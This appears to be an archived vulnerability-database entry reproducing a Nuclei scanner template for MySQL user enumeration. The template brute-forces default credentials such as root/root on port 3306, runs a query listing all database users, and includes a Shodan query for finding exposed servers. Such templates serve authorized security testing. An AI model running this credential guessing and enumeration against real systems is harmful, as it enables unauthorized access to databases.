---
title: 'mysql-user-enum: MySQL - User Enumeration'
cve: ''
severity: 高危
type: ''
vendor: oracle
product: MySQL
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/javascript/enumeration/mysql/mysql-user-enum.yaml
biupoc_url: https://poc.biu.life/ti/WbeM94TJCRRtoV3yUEojyct6KAHy-tvBtbjjPhd8PxFuc2zjqFTThjzdWwtVpgeINRZ7mi-fsJrBg3pVl6Y
references:
- https://nmap.org/nsedoc/scripts/mysql-enum.html
- https://www.exploit-db.com/exploits/23081
- https://raghavendrap120.medium.com/mysql-enumeration-ecd1386489dc
- https://github.com/nmap/nmap/issues/2767
- https://hackviser.com/tactics/pentesting/services/mysql
---

# mysql-user-enum: MySQL - User Enumeration

> 数据来源：[BiuPoC](https://poc.biu.life/ti/WbeM94TJCRRtoV3yUEojyct6KAHy-tvBtbjjPhd8PxFuc2zjqFTThjzdWwtVpgeINRZ7mi-fsJrBg3pVl6Y) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：MySQL
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Attempts to list all users on a MySQL server.

## PoC

```yaml
id: mysql-user-enum

info:
  name: MySQL - User Enumeration
  author: pussycat0x
  severity: high
  description: |
    Attempts to list all users on a MySQL server.
  reference:
    - https://nmap.org/nsedoc/scripts/mysql-users.html
  metadata:
    verified: true
    max-request: 16
    shodan-query: "port:3306"
  tags: js,mysql,network,enum,discovery

javascript:
  - pre-condition: |
      isPortOpen(Host,Port);
    code: |
      let m = require('nuclei/mysql');
      let c = m.MySQLClient();
      let response = c.ExecuteQuery(Host,Port,User,Pass,Query);
      Export(response);

    args:
      Host: "{{Host}}"
      Port: "3306"
      Query: "SELECT DISTINCT user FROM mysql.user;"
      User: "{{usernames}}"
      Pass: "{{passwords}}"

    payloads:
      usernames:
        - root
        - admin
        - mysql
        - test
      passwords:
        - root
        - admin
        - mysql
        - test
    attack: clusterbomb

    stop-at-first-match: true
    matchers:
      - type: dsl
        dsl:
          - "success == true"

    extractors:
      - type: json
        part: response
        json:
          - '.Rows[].user'
# digest: 4a0a00473045022100c6007ccdb2caeee64dd1a47b386d8b30acf9066d1db249ddaf03d55118e00c7102200b41460832d38f1b45c25135d68973521495b5b5c1a74ab4d1560e888e0c15cc:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_mysql-user-enum-mysql-user-enumeration.yaml`](../../pocs/2025/2025_mysql-user-enum-mysql-user-enumeration.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/javascript/enumeration/mysql/mysql-user-enum.yaml
- https://nmap.org/nsedoc/scripts/mysql-enum.html
- https://www.exploit-db.com/exploits/23081
- https://raghavendrap120.medium.com/mysql-enumeration-ecd1386489dc
- https://github.com/nmap/nmap/issues/2767
- https://hackviser.com/tactics/pentesting/services/mysql
